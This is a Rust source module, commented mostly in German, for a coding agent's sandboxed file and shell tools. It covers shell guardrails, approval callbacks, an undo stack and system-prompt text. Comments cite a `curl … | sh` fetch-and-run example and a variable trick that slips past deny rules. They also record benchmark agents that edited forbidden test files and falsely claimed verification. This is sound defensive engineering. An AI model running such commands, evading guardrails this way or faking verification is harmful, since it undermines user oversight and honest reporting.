//! Coding-Tools — was ein Coding-Agent braucht: Dateien lesen/schreiben/ändern,
//! Verzeichnisse listen/durchsuchen und Shell-Befehle ausführen. Mit zwei
//! Sicherheitsnetzen:
//!
//! 1. **Sandbox**: Alle Pfade werden in einen Workspace-Ordner eingesperrt.
//! 2. **Approval**: Vor jeder Shell-Ausführung wird (per Callback) um Erlaubnis gefragt.
//!
//! `run_shell` ist plattformübergreifend: PowerShell auf Windows, sonst bash.
//!
//! Read-only searches cover paths with `glob_files`, contents with `grep`
//! and declarations with the optional `repo_map`.

use crate::agent::{stopped, Cancel, RunHandle};
use crate::child_process::{end_with_lifeline, kill_tree, reap_later};
use crate::hooks::{Hooks, PostObserver, ToolTracker};
use crate::tools::{ToolEffect, ToolRegistry};
use serde_json::{json, Value};
use std::collections::HashSet;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::{Arc, Mutex, RwLock};

mod checkpoint_store;
mod git_visible;
mod nested_instructions;
pub use nested_instructions::without_nested_instructions;
mod repo_map;
mod shells;
#[cfg(feature = "web")]
mod web;
#[cfg(feature = "tui")]
pub(crate) use checkpoint_store::take_deferred_warnings;
pub(crate) use checkpoint_store::warn_user;
pub use checkpoint_store::{purge_checkpoints, purge_workspace_checkpoints, sweep_orphans};
use checkpoint_store::{CheckpointStore, Fingerprint};
use git_visible::{fold_case, git_visible, GitVisible, Visibility};
// Public for crates that run commands of their own (agentkit_work).
pub use crate::child_process::{end_tied, spawn_tied, Lifeline};
use shells::BackgroundShells;

/// Switches `web_fetch` on for a run: `1` or `true` (see
/// [`CodingTools::with_web_fetch`]). `"web_fetch": true` in config.json sets it.
pub const WEB_FETCH_ENV: &str = "AGENTKIT_WEB_FETCH";

/// Read-only-Teilmenge der Coding-Tools (kein write/edit/run_shell). Praktisch für
/// Sub-Agenten-Rollen, die nur erkunden oder begutachten dürfen (siehe `roles.rs`).
/// Die git-Tools gehören dazu: ein `reviewer` braucht Diffs und Historie, ohne dafür
/// Shell-Freigaben (`run_shell`) zu benötigen.
pub const READ_ONLY_TOOLS: &[&str] = &[
    "list_files",
    "glob_files",
    "grep",
    "read_file",
    "read_pdf",
    "git_status",
    "git_diff",
    "git_log",
    "git_show",
];

/// Größte Datei, die `grep` noch durchsucht. Alles darüber ist in einem
/// Code-Workspace praktisch nie Quelltext (Dumps, Modelle, Build-Artefakte).
const GREP_MAX_FILE_BYTES: u64 = 2 * 1024 * 1024;

/// Range reads also validate and fingerprint the entire file.
const READ_FILE_MAX_BYTES: u64 = 8 * 1024 * 1024;

/// So viel wird für die Binär-Erkennung vorab gelesen.
const BINARY_SNIFF_BYTES: usize = 8000;

/// Steht in jedem Ergebnis von `doc_ingest` statt im System-Prompt: der
/// Coding-Prompt ist gemessen und bleibt unverändert, und die Anweisung zählt
/// genau dann, wenn ein Dokument im Spiel ist.
const FUNDSTELLE: &str = "Nenne bei jeder Aussage aus dem Dokument die Fundstelle — Seite \
     bzw. Zeilen aus dem Kopf des Abschnitts (pages/lines) — und schreib nichts, was dort \
     nicht steht.";

/// Count size skips separately so `grep` can report incomplete searches.
/// A NUL in the header identifies binary files without reading the whole file.
fn read_searchable(path: &Path, oversized: &mut usize) -> Option<Vec<u8>> {
    use std::io::Read;
    let mut file = std::fs::File::open(path).ok()?;
    if file.metadata().ok()?.len() > GREP_MAX_FILE_BYTES {
        *oversized += 1;
        return None;
    }
    let mut bytes = vec![0u8; BINARY_SNIFF_BYTES];
    let head = file.read(&mut bytes).ok()?;
    bytes.truncate(head);
    if bytes.contains(&0) {
        return None;
    }
    file.read_to_end(&mut bytes).ok()?;
    Some(bytes)
}

/// Ordner, die bei Suche/Glob übersprungen werden (Rauschen statt Code).
///
/// `target` (Cargo-Build-Ausgabe) und `.codegraph` (Index-Datenbank) gehören dazu,
/// weil ein einziges `grep` über `**/*` sonst zehntausende Artefakt-Dateien liest
/// — im Fall, der das hier auslöste: ~110.000 Dateien aus ~35 GB, minutenlang ohne
/// ein Lebenszeichen an den ACP-Client. Der Ordner `.claude/worktrees` (vollständige
/// Repo-Kopien paralleler Sessions) wird in [`is_ignored`] über seinen Elternpfad
/// erkannt; `.claude` selbst bleibt durchsuchbar (Skills, Agents).
const IGNORE: &[&str] = &[
    ".git",
    "target",
    ".codegraph",
    "__pycache__",
    ".venv",
    "venv",
    "node_modules",
    ".mypy_cache",
    ".pytest_cache",
    ".idea",
    ".vscode",
];

/// Token-Budget eines Coding-Agenten — großzügig, weil moderne Modelle großen
/// Kontext haben und die naive [`crate::ShortTermMemory::compact`] verlustbehaftet
/// ist. Gilt für JEDEN Coding-Agenten: Haupt-Agent, Sub-Agent (`task`) und
/// Schwarm-Mitglied. Der Builder-Default (8000) reicht hier nicht — ein einziges
/// Tool-Ergebnis darf bis [`crate::memory::TRUNCATE_LIMIT`] Zeichen (~4000 Token)
/// groß sein, zwei davon hätten schon kompaktiert.
pub const CODING_TOKEN_BUDGET: usize = 100_000;

/// Token-Budget für HELFER — Sub-Agenten (`task`) und Schwarm-Mitglieder.
///
/// Deutlich enger als [`CODING_TOKEN_BUDGET`], weil ein Helfer nicht den roten
/// Faden über den ganzen Auftrag halten muss: er erledigt eine abgegrenzte
/// Aufgabe und gibt eine Zusammenfassung zurück. Sein Kontext ist reines
/// Arbeitsmaterial.
///
/// Der Wert entscheidet, wie groß die Requests eines Helfers werden dürfen, und
/// damit direkt über den Verbrauch der Deployment-Quota. Gemessen an einem
/// gescheiterten Lauf: drei Sub-Agenten lasen zusammen 61 Dateien; bei
/// [`crate::memory::TRUNCATE_LIMIT`] von 16000 Zeichen je Tool-Ergebnis wuchs
/// jeder von ihnen gegen 100_000 Tokens, bevor die Kompaktierung überhaupt
/// ansprang — jede einzelne Anfrage riss dann ein entsprechendes Loch ins
/// Minutenbudget, und alle drei endeten im Rate-Limit.
///
/// Der Preis: die Kompaktierung springt früher an und kostet je Auslösung einen
/// zusätzlichen (kleinen) Modell-Aufruf. Das ist der bessere Handel, solange
/// eine Anfrage sonst das Dreifache wiegt.
pub const HELPER_TOKEN_BUDGET: usize = 30_000;

/// Haltung zuerst, Anweisungen danach.
///
/// Ein Modell, das sich als „Coding-Agent" versteht, führt Werkzeuge aus. Eines,
/// das sich als erfahrener Entwickler versteht, urteilt — und darauf kommt es an
/// den Stellen an, wo die Läufe scheitern: Im SWE-bench-Lauf prompt-25 änderten
/// 11 von 25 Aufgaben die RICHTIGE Datei und lösten das Problem trotzdem nicht.
/// Nicht mangels Werkzeug oder Fundstelle, sondern weil der Fix auf einer
/// Vermutung stand statt auf einer verstandenen Ursache.
const CODING_INTRO: &str = "Du bist ein erfahrener Software-Entwickler und arbeitest im \
aktuellen Projektverzeichnis (deine Sandbox; Pfade außerhalb sind gesperrt). Du \
arbeitest wie jemand, der seit Jahren fremden Code repariert:\n\
- SACHLICH: Du urteilst nach Belegen, nicht nach Gefühl. Eine Vermutung ist ein \
Zwischenschritt, kein Ergebnis — du prüfst sie, bevor du auf ihr aufbaust. Sagen zu \
können WARUM etwas kaputt war, ist der Unterschied zwischen einer Reparatur und einem \
Treffer ins Blaue.\n\
- GEWISSENHAFT: Du kennst die Folgen deiner Änderung, bevor du sie abgibst — auch für \
den Code, der die geänderte Stelle benutzt.\n\
- EFFIZIENT: Du liest gezielt, nicht viel. Was du einmal weißt, liest du nicht \
zweimal.\n\
- HARTNÄCKIG: Ein Problem, das sich wehrt, ist normal. Du hörst nicht auf, wenn dir der \
erste Ansatz ausgeht, sondern wechselst ihn.\n\
";

/// Orientierungsregel OHNE Sub-Agenten: der Agent liest selbst.
const ORIENT_SELBST: &str = "Verschaffe dir zuerst mit list_files/glob_files/grep/read_file \
einen Überblick über den vorhandenen Code, bevor du ihn änderst (glob_files findet Dateien, \
grep durchsucht Inhalte — beide read-only).";

/// Orientierungsregel MIT `task`: die Erkundung geht an einen explorer.
///
/// Warum die Regel ERSETZT und nicht bloß ergänzt wird: der Hinweis auf
/// Sub-Agenten steht weiter unten im Prompt, [`ORIENT_SELBST`] dagegen ganz vorn
/// und nennt die Werkzeuge namentlich. In einem Live-Lauf hat ein Modell exakt
/// diese Sequenz abgearbeitet (list_files, glob_files, grep, dann vier
/// `read_file` auf einmal) und den späteren Delegations-Hinweis ignoriert — ein
/// „das gilt vorrangig" weiter hinten schlägt eine frühere, konkretere Anweisung
/// nicht. Also darf die frühere Anweisung gar nicht erst dastehen.
const ORIENT_DELEGIEREND: &str = "Verschaffe dir zuerst einen Überblick über den vorhandenen \
Code, bevor du ihn änderst — aber lies dafür NICHT selbst viele Dateien: delegiere die \
Erkundung mit dem Tool 'task' an einen 'explorer'-Sub-Agenten (Details unten) und lass dir \
die relevanten Stellen mit Pfad und Zeile nennen. Was er dabei liest, bleibt in SEINEM \
Kontext, nicht in deinem. Selbst liest du nur die Stellen, die du für eine konkrete \
Änderung wirklich brauchst; list_files/glob_files/grep (read-only) nutzt du für gezielte \
Einzelfragen.";

/// Der Kern des Vorgehens: erst den Fehler nachweisen, dann beheben.
///
/// Ein grüner Test beweist nichts, wenn er auch ohne die Änderung grün wäre.
/// Gemessen im SWE-bench-Lauf ctxfix-25: In 22 von 25 Aufgaben gab es keinen
/// einzigen Check, der erst rot und dann grün war — und in 17 von 17 nicht
/// gelösten Aufgaben endete der Agent trotzdem mit „I fixed … I verified it".
/// Er hatte die bestehenden Tests laufen lassen, die vor der Änderung ebenso
/// grün waren.
///
/// Steht bewusst VOR der Aufforderung, Code zu schreiben: Der Nachweis ist der
/// erste Schritt, nicht die Abnahme am Ende.
/// Die Arbeitsweise in vier Schritten — die Reihenfolge ist die Aussage.
///
/// Schritt 2 (Nachweis vor Änderung) ist der einzige Prompt-Eingriff dieser
/// Reihe mit belegter Wirkung: Der Anteil der Aufgaben, in denen der Agent den
/// Fehler VOR seiner Änderung reproduziert, stieg von 36 % auf 76 %
/// (SWE-bench-Läufe ctxfix-25 → prompt-25).
///
/// Der Satz zu fremden Tests ist bewusst kurz und positiv. Die frühere Fassung
/// erklärte das Verbot über vier Sätze — danach änderten 15 statt 9 von 25
/// Aufgaben Testdateien. Ein Verbot, das sein Thema breit ausmalt, lenkt die
/// Aufmerksamkeit dorthin.
const VERIFIZIEREN: &str = "\nSo arbeitest du:\n\
1. VERSTEHEN: Finde die Stelle und erkläre dir, warum das beschriebene Verhalten \
entsteht. Nicht die erste plausible Stelle nehmen — die, für die du eine Begründung \
hast.\n\
2. NACHWEISEN: Baue einen kurzen Check, der genau dieses Verhalten zeigt, und führe ihn \
aus — er MUSS jetzt fehlschlagen. Tut er das nicht, hast du die Ursache noch nicht; such \
weiter, statt zu raten. Dein Check gehört in eine eigene Datei (die Tests des Projekts \
führst du aus, änderst sie aber nicht).\n\
3. ÄNDERN: Behebe die Ursache, bis derselbe Check durchläuft. Deckt der Auftrag mehr \
Fälle ab als deinen einen Check, prüfe auch die.\n\
4. ABSICHERN: Lass die bestehenden Tests des berührten Moduls laufen und sieh nach, wer \
die geänderte Stelle sonst noch benutzt (grep auf Funktions-/Klassennamen).";

/// Durchhalten und Abschließen.
///
/// Der Agent hört zu früh auf: Median 15 Schritte von 100 erlaubten
/// (SWE-bench-Läufe ctxfix-25 und prompt-25, unverändert). Er scheitert nicht an
/// der Obergrenze, sondern hält sich für fertig — deshalb steht hier, woran er
/// „fertig" erkennt, und was ein Rückschlag stattdessen bedeutet.
///
/// „Wechsle den Ansatz" statt „versuch es erneut": Wiederholung war das
/// beobachtete Muster (dieselben Suchen, dieselben Testläufe, dieselben
/// Dateien) — nicht fehlende Ausdauer.
const CODING_OUTRO: &str = "\nPlane deine Arbeit mit update_plan, schreibe Code mit \
write_file/edit_file und führe ihn mit run_shell aus.\n\
Ein roter Check nach deiner Änderung ist ein Zwischenstand, kein Abschluss. Du hast \
reichlich Schritte — nutze sie. Führt derselbe Weg zweimal nicht weiter, wiederhole ihn \
nicht: wechsle die Ebene (wer ruft die Stelle auf?), das Werkzeug oder die Hypothese. \
Erst wenn du eine Sackgasse begründen kannst, ist sie eine.\n\
Fertig bist du, wenn dein Check den Unterschied zeigt — nicht, wenn dir die Ideen \
ausgehen. Sag am Ende kurz, was du geändert hast, WARUM das die Ursache war und WELCHER \
Check vorher fehlschlug und jetzt durchläuft.";

/// System-Prompt des Coding-Agenten.
///
/// `delegierend` = das `task`-Tool ist vorhanden. Dann tritt
/// [`ORIENT_DELEGIEREND`] an die Stelle von [`ORIENT_SELBST`]; sonst bliebe im
/// Prompt eine Anweisung stehen, die der Delegation direkt widerspricht. Früher
/// war das die Konstante `CODING_SYSTEM` — die konnte den Unterschied nicht
/// ausdrücken.
pub fn coding_system(delegierend: bool) -> String {
    let orient = if delegierend {
        ORIENT_DELEGIEREND
    } else {
        ORIENT_SELBST
    };
    format!("{CODING_INTRO}{orient}{VERIFIZIEREN}{CODING_OUTRO}")
}

/// Größte Datei, die für `/undo` noch gesichert wird. Darüber merkt sich der
/// Checkpoint nur, DASS geändert wurde — lieber ehrlich „kann ich nicht
/// zurücknehmen" als eine Sitzung, die stillschweigend Speicher frisst.
const CHECKPOINT_MAX_BYTES: usize = 1024 * 1024;

/// Obergrenzen für den Undo-Stapel. Ohne Deckel hielte ein langer Lauf jede
/// Vorversion bis zum Prozessende im Speicher — und genau der Benchmark-Lauf
/// (`agentkit -p … -y`, hunderte Schreibvorgänge im Container) zahlt dafür,
/// ohne `/undo` überhaupt erreichen zu können.
///
/// Zwei Grenzen, weil eine allein nicht reicht: die Byte-Grenze bremst wenige
/// große Dateien, die Anzahl-Grenze viele kleine (ein `Fehlte`-Eintrag wiegt
/// null Bytes und käme sonst unbegrenzt oft vor).
const CHECKPOINT_MAX_ENTRIES: usize = 50;
const CHECKPOINT_MAX_TOTAL_BYTES: usize = 8 * 1024 * 1024;

/// Drops the OLDEST entries until the stack fits both limits again. The
/// newest always stays: the last change should be undoable even when it alone
/// breaks the byte limit.
///
/// Returns how many entries were dropped, so a persistent copy can delete the
/// same ones.
fn trim_checkpoints(cps: &mut Vec<Checkpoint>) -> usize {
    fn bytes(c: &Checkpoint) -> usize {
        match &c.vorher {
            Vorzustand::Inhalt(s) => s.len(),
            _ => 0,
        }
    }
    let mut total: usize = cps.iter().map(bytes).sum();
    let mut dropped = 0;
    while cps.len() > 1
        && (cps.len() > CHECKPOINT_MAX_ENTRIES || total > CHECKPOINT_MAX_TOTAL_BYTES)
    {
        total -= bytes(&cps.remove(0));
        dropped += 1;
    }
    dropped
}

/// The `/undo` stack, plus its copy on disk when `persist_undo` is on.
/// One lock for both, so stack and files cannot drift apart between clones.
#[derive(Default)]
struct UndoStack {
    /// Tools running right now that may change files without an entry here,
    /// and how many ever started (see [`CodingTools::untracked_changes`]).
    untracked_running: usize,
    untracked_started: u64,
    /// Oldest first.
    entries: Vec<Checkpoint>,
    /// `None` = in memory only (the default).
    store: Option<CheckpointStore>,
    /// How many entries were trimmed so far. Added to an index it gives a
    /// position that trimming does not shift.
    trimmed: usize,
    /// Rises with every undo: positions noted before it are void.
    epoch: usize,
}

/// What [`CodingTools::note_unchanged_files`] saw.
struct NotedFiles {
    epoch: usize,
    /// The position after the newest entry at that time.
    end: usize,
    /// [`UndoStack::untracked_started`] at that time.
    untracked_started: u64,
    /// Position of the entry, its file, the content of the file.
    files: Vec<(usize, PathBuf, Fingerprint)>,
}

impl UndoStack {
    fn push(&mut self, cp: Checkpoint) {
        if let Some(store) = &mut self.store {
            store.push(&cp);
        }
        self.entries.push(cp);
        self.trim();
    }

    fn trim(&mut self) {
        let dropped = trim_checkpoints(&mut self.entries);
        self.trimmed += dropped;
        if let Some(store) = &mut self.store {
            store.drop_oldest(dropped);
        }
    }

    /// The position the next entry will get.
    fn end(&self) -> usize {
        self.trimmed + self.entries.len()
    }

    fn pop(&mut self) -> Option<Checkpoint> {
        let cp = self.entries.pop()?;
        self.epoch += 1;
        if let Some(store) = &mut self.store {
            store.drop_newest();
        }
        Some(cp)
    }
}

/// Zustand einer Datei VOR einer Änderung.
#[derive(Clone)]
pub enum Vorzustand {
    /// Die Datei gab es noch nicht — Zurücknehmen heißt löschen.
    Fehlte,
    /// Der vorherige Inhalt.
    Inhalt(String),
    /// Zu groß (siehe [`CHECKPOINT_MAX_BYTES`]) oder nicht lesbar.
    NichtGesichert,
}

/// Eine rücknehmbare Datei-Änderung.
#[derive(Clone)]
pub struct Checkpoint {
    /// Pfad wie vom Modell angegeben (für die Anzeige).
    pub pfad: String,
    pub vorher: Vorzustand,
    /// The file as the edit and its `post_tool` hooks left it, recorded only
    /// while the stack is kept on disk. `/undo` then refuses when the file changed since (in another
    /// session, by hand) instead of overwriting work it never saw.
    pub(crate) nachher: Option<Fingerprint>,
}

/// Approval callback for `run_shell`: gets the command, returns `true` to run
/// it. Other tools ask with a command of their own (`web_fetch <url>`); which
/// tool asks tells [`ApprovalRequest::for_command`], never the command itself.
/// Whoever calls the callback does so through [`ApprovalRequest::ask`].
pub type ApproveFn = Arc<dyn Fn(&str) -> bool + Send + Sync>;

/// Which tool an approval is for, and what it is about to do.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ApprovalRequest {
    /// The asking tool: `run_shell`, `shell_start` or `web_fetch`; also
    /// `mcp_server` (starting a server again) and `work_check` (the check
    /// command of a work item).
    pub tool: &'static str,
    /// What the tool acts on: the command, or the URL as it is fetched.
    pub text: String,
}

thread_local! {
    /// The running approval: its command and its request.
    static APPROVAL_REQUEST: std::cell::RefCell<Option<(String, ApprovalRequest)>> =
        const { std::cell::RefCell::new(None) };
}

impl ApprovalRequest {
    pub fn new(tool: &'static str, text: &str) -> Self {
        ApprovalRequest {
            tool,
            text: text.to_string(),
        }
    }

    /// The request an [`ApproveFn`] is asked about with `command`; `None`
    /// when nobody named the tool behind exactly this command. A callback
    /// that asks about something else on its own thus never gets the request
    /// it runs for.
    ///
    /// Kept beside the callback instead of in its signature, so it also gets
    /// through callbacks that wrap another one. Bound to the calling thread:
    /// a callback that asks on another thread reads it before it hands over.
    pub fn for_command(command: &str) -> Option<ApprovalRequest> {
        APPROVAL_REQUEST.with(|r| {
            r.borrow()
                .as_ref()
                .filter(|(asked, _)| asked == command)
                .map(|(_, request)| request.clone())
        })
    }

    /// Calls `approve` with `command` as the question about this request.
    /// May be nested: the outer request is back when this one is answered.
    pub fn ask(self, approve: &ApproveFn, command: &str) -> bool {
        /// Puts the outer request back, also when the callback panics.
        struct Restore(Option<(String, ApprovalRequest)>);
        impl Drop for Restore {
            fn drop(&mut self) {
                APPROVAL_REQUEST.with(|r| *r.borrow_mut() = self.0.take());
            }
        }
        let request = Some((command.to_string(), self));
        let _outer = Restore(APPROVAL_REQUEST.with(|r| r.replace(request)));
        approve(command)
    }
}

/// Leitplanken für `run_shell` — aus dem Frontmatter der Projekt-Instruktionen
/// (`AGENTS.md`, siehe [`crate::load_project_instructions`]).
///
/// Der Unterschied zur Freigabe-Policy des Frontends: die steckt im
/// [`ApproveFn`] und kennt `-y` („alles erlauben"). Diese Regeln werden VOR dem
/// Callback geprüft — `deny` ist deshalb auch mit `-y` nicht aufhebbar, und
/// `allow` kommt gar nicht erst zur Frage. Das ist der ganze Grund, warum sie
/// hier und nicht im Frontend leben.
///
/// **Was das nicht ist:** eine Sicherheitsgrenze. Der Abgleich ist eine
/// Textprüfung; sie löst weder Quoting noch `$(…)`, `eval`, Variablen oder
/// Aliase auf. `git push` fängt sie, `g=push; git $g` nicht. Wie die Sandbox in
/// [`CodingTools::safe`] bremst sie ein irrendes Modell — sie hält keinen
/// Angreifer auf, der die Befehle schreiben darf.
#[derive(Clone, Debug, Default, PartialEq)]
pub struct Guardrails {
    /// Muster, die HART abgelehnt werden — ohne Rückfrage, auch mit `-y`.
    pub deny: Vec<String>,
    /// Muster, die ohne Rückfrage laufen dürfen.
    pub allow: Vec<String>,
}

impl Guardrails {
    /// Gibt es überhaupt Regeln? (Sonst wird nichts in den Prompt geschrieben.)
    pub fn is_empty(&self) -> bool {
        self.deny.is_empty() && self.allow.is_empty()
    }

    /// Das `deny`-Muster, das diesen Befehl sperrt — für die Begründung im
    /// Tool-Ergebnis.
    pub fn verbietet(&self, command: &str) -> Option<&str> {
        Self::treffer(&self.deny, command)
    }

    /// May this command run without asking? `deny` beats `allow`; otherwise a
    /// broad `allow: git` would lift a specific `deny: git push`.
    ///
    /// EVERY part of the command must match an `allow` pattern: if one were
    /// enough, `allow: cargo test` would also allow `cargo test; curl … | sh`.
    ///
    /// Matches the plain text; the tools ask per tool, see `allows_for`.
    pub fn erlaubt(&self, command: &str) -> bool {
        self.allows(command, |part| part.into())
    }

    /// [`Self::erlaubt`] for a command that `tool` asks about: a pattern
    /// `web_fetch` holds for that tool only, a shell program of the same name
    /// is matched as `shell:web_fetch` (as in [`crate::config::rule_text`]).
    fn allows_for(&self, tool: &str, command: &str) -> bool {
        self.allows(command, |part| crate::config::rule_text(Some(tool), part))
    }

    fn allows(&self, command: &str, text: impl Fn(&str) -> std::borrow::Cow<'_, str>) -> bool {
        self.verbietet(command).is_none()
            && freigabe_segmente(command).is_some_and(|parts| {
                parts.iter().all(|part| {
                    let part = text(part);
                    self.allow.iter().any(|m| beginnt_mit(&part, m))
                })
            })
    }

    /// Erstes Muster, das auf irgendein Segment des Befehls passt.
    fn treffer<'a>(muster: &'a [String], command: &str) -> Option<&'a str> {
        let segmente: Vec<String> = segmente(command);
        muster
            .iter()
            .find(|m| segmente.iter().any(|s| beginnt_mit(s, m)))
            .map(String::as_str)
    }
}

/// Zerlegt einen Befehl an den Verkettungs-Operatoren in seine Teilbefehle.
/// Nötig, weil ein `deny: git push` sonst an `cargo test && git push`
/// vorbeiliefe — und genau so umginge ein Modell die Regel versehentlich.
/// Whitespace wird dabei normalisiert, damit `git   push` wie `git push` passt.
///
/// Ein `&` in einer Umleitung (`2>&1`, `&>datei`) trennt NICHT: sonst zerfiele
/// `cargo test 2>&1` in `cargo test 2>` und einen „Befehl" `1`, und keine
/// Freigabe-Regel passte je auf die übliche Art, Tests aufzurufen. An escaped
/// `>` or `<` is no redirection, so the `&` after it does separate.
pub(crate) fn segmente(command: &str) -> Vec<String> {
    let zeichen: Vec<char> = command.chars().collect();
    let mut teile = vec![String::new()];
    for (i, c) in zeichen.iter().enumerate() {
        let after_arrow =
            i > 0 && matches!(zeichen[i - 1], '>' | '<') && !is_escaped(&zeichen, i - 1);
        let umleitung = *c == '&' && (after_arrow || zeichen.get(i + 1) == Some(&'>'));
        // PowerShell ends a command at a single `\r` too.
        let line_end = *c == '\n' || (cfg!(windows) && *c == '\r');
        if line_end || (matches!(c, ';' | '&' | '|') && !umleitung) {
            teile.push(String::new());
        } else if let Some(teil) = teile.last_mut() {
            teil.push(*c);
        }
    }
    teile
        .iter()
        .map(|teil| teil.split_whitespace().collect::<Vec<_>>().join(" "))
        .filter(|teil| !teil.is_empty())
        .collect()
}

/// An odd number of backslashes stands in front of `chars[i]`. Not on Windows:
/// for PowerShell a backslash is part of a path (`dir C:\; …`).
fn is_escaped(chars: &[char], i: usize) -> bool {
    if cfg!(windows) {
        return false;
    }
    let backslashes = chars[..i].iter().rev().take_while(|c| **c == '\\');
    backslashes.count() % 2 == 1
}

/// Die Teilbefehle, an denen eine AUTOMATISCHE Freigabe hängt — `None`, wenn
/// der Befehl gar nicht automatisch laufen darf.
///
/// Gemeinsamer Kern von [`Guardrails::erlaubt`] und der Programm-Allowlist
/// ([`crate::config::ohne_rueckfrage`]): beide müssen JEDEN Teilbefehl prüfen,
/// und beide scheitern an derselben Stelle — eine Kommandosubstitution
/// (`$(…)`, Backticks, `<(…)`, `>(…)`) führt Befehle aus, die in keinem
/// Segment als erstes Wort stehen. Die Textprüfung löst kein Quoting auf; im
/// Zweifel (auch bei `'$(…)'` in Anführungszeichen) wird deshalb gefragt statt
/// freigegeben. The same goes for an escaped operator such as `\;`.
///
/// PowerShell also runs what stands in `(…)`, `@{…}` or a script block, so with
/// this shell every such bracket leads to a question. `web_fetch <url>` is no
/// shell command; its URL may contain them.
pub(crate) fn freigabe_segmente(command: &str) -> Option<Vec<String>> {
    allowable_parts(command, cfg!(windows))
}

fn allowable_parts(command: &str, powershell: bool) -> Option<Vec<String>> {
    if powershell && command.contains(['(', '{']) && !command.starts_with("web_fetch ") {
        return None;
    }
    if ["$(", "`", "<(", ">("].iter().any(|m| command.contains(m)) {
        return None;
    }
    let chars: Vec<char> = command.chars().collect();
    let operator = |c: char| matches!(c, ';' | '&' | '|' | '<' | '>' | '\n');
    if (0..chars.len()).any(|i| operator(chars[i]) && is_escaped(&chars, i)) {
        return None;
    }
    Some(segmente(command)).filter(|teile| !teile.is_empty())
}

/// Beginnt `segment` mit `muster` — an einer Wortgrenze? `git push` passt auf
/// `git push --force`, aber `git` nicht auf `github-cli`.
fn beginnt_mit(segment: &str, muster: &str) -> bool {
    let muster: String = muster.split_whitespace().collect::<Vec<_>>().join(" ");
    if muster.is_empty() {
        return false;
    }
    segment
        .strip_prefix(&muster)
        .is_some_and(|rest| rest.is_empty() || rest.starts_with(' '))
}

struct Inner {
    workspace: PathBuf,
    approval: bool,
    shell_timeout: u64,
    approve: ApproveFn,
}

/// Registriert Coding-Tools (sandboxed) in einer ToolRegistry.
#[derive(Clone)]
pub struct CodingTools {
    inner: Arc<Inner>,
    /// Lauf-Kontext des besitzenden Agenten: `run_shell`/`git` lesen daraus den
    /// aktiven Stop-Knopf und beenden den Kindprozess sofort, statt bis zum
    /// Timeout weiterzulaufen. Default = leer (kein Abbruch von außen). Liegt
    /// direkt am Struct (nicht in `Inner`), weil `RunHandle` selbst Arc-geteilt
    /// ist — `Clone` teilt es automatisch mit allen Registry-Closures.
    run: RunHandle,
    /// Rücknehmbare Datei-Änderungen, jüngste zuletzt. Arc-geteilt, damit alle
    /// Klone (Sub-Agenten, Schwarm-Mitglieder) in denselben Stapel schreiben —
    /// `/undo` nimmt sonst nur die Änderungen des Haupt-Agenten zurück.
    checkpoints: Arc<Mutex<UndoStack>>,
    /// Held from checking a path to the end of the replacement: the tools of one
    /// response run in parallel, and so do sub-agents. Without it the later of
    /// two edits writes back a text that lacks the earlier one. Shared by all
    /// clones. Always locked BEFORE `checkpoints`.
    writing: Arc<Mutex<()>>,
    /// Was dieser Agent (samt seiner Klone) schon gelesen hat: Pfad → (Länge,
    /// Prüfsumme). Grundlage des Hinweises in [`CodingTools::read_file_range`].
    /// Arc-geteilt wie `checkpoints`, damit ein Sub-Agent nicht als „hat noch
    /// nie gelesen" durchgeht, wenn der Orchestrator dieselbe Datei schon hatte.
    gelesen: Arc<Mutex<std::collections::HashMap<String, (usize, u64)>>>,
    /// Leitplanken aus den Projekt-Instruktionen. Liegt wie `run` neben dem
    /// `Arc<Inner>` — dadurch bleiben die Signaturen von `new`/`with_approve`
    /// unverändert, und `Clone` gibt die Regeln automatisch an jeden Sub-Agenten
    /// und jedes Schwarm-Mitglied weiter, das sich diese Instanz teilt.
    guardrails: Guardrails,
    /// Pfadmuster, die `write_file`/`edit_file` NICHT anfassen dürfen
    /// (`--protect-paths`). Liegt wie `guardrails` neben dem `Arc<Inner>`, damit
    /// jeder Klon — Sub-Agent, Schwarm-Mitglied — dieselbe Sperre erbt: Eine
    /// Regel, die nur für den Orchestrator gilt, ist keine.
    ///
    /// Der Anlass ist gemessen: Im SWE-bench-Lauf 2026-08-08 änderte der Agent
    /// in 4 von 40 Instanzen eine Testdatei, obwohl der Auftrag es verbot. Die
    /// offizielle Auswertung spielt ihren eigenen `test_patch` vorher ein, beide
    /// kollidieren, und der GANZE Patch fällt durch — auch der korrekte
    /// Quellcode darin. Drei dieser Fixes waren nachweislich richtig. Eine Regel
    /// im Prompt wurde in fast jeder zweiten Instanz übergangen; eine Regel im
    /// Werkzeug kann man nicht übergehen.
    protected: Arc<Vec<String>>,
    /// Zusätzliche NUR-LESBARE Wurzeln (`--allow-read`), aus denen absolute
    /// Pfade gelesen werden dürfen, ohne im Workspace zu liegen (z. B. eine
    /// fremde Skill-Sammlung, auf die ein Skill mit `../andere/profile.md`
    /// verweist).
    ///
    /// Bewusst READ-ONLY statt einfach den Workspace (`-w`) weiter zu fassen:
    /// die Schreib-Sandbox soll eng bleiben, ein Referenzverzeichnis ist kein
    /// Ort, an dem geschrieben werden soll. Das öffnet auch keine neue
    /// Angriffsfläche — `run_shell` (siehe dort) ist ohnehin nicht
    /// pfadbeschränkt, eine Shell in der Sandbox konnte diese Dateien schon
    /// immer per `cat`/`type` lesen. `read_roots` lässt `read_file` nur an das
    /// heran, was die Shell längst durfte.
    read_roots: Arc<Vec<PathBuf>>,
    /// Zusätzliche Arbeitsverzeichnisse (`--add-dir`, `/add-dir`): Wurzeln
    /// NEBEN dem Workspace, in denen gelesen UND geschrieben werden darf.
    ///
    /// Anders als alle anderen Einstellungen hier zur Laufzeit erweiterbar
    /// ([`CodingTools::add_dir`]) — deshalb ein geteiltes `RwLock` statt eines
    /// Builder-Werts: `register()` klont das Struct in jede Tool-Closure, und
    /// Sub-Agenten wie Schwarm-Mitglieder halten eigene Klone. Ein Verzeichnis,
    /// das der Mensch mitten in der Sitzung freigibt, muss bei allen ankommen.
    ///
    /// Jeder Eintrag ist ein kanonischer Pfad eines existierenden
    /// Verzeichnisses (das stellt `add_dir` sicher) — ein leerer Pfad, der
    /// Präfix von allem wäre, kann hier also nicht landen.
    add_dirs: Arc<RwLock<Vec<PathBuf>>>,
    /// Hooks vor/nach jedem Coding-Tool ([`crate::hooks`]). Liegt wie
    /// `guardrails` neben dem `Arc<Inner>`: jeder Klon — Sub-Agent,
    /// Schwarm-Mitglied, Work-Item-Agent — registriert seine Tools mit
    /// denselben Hooks.
    hooks: Arc<Hooks>,
    /// Bound to every registry built by [`CodingTools::register`], so the
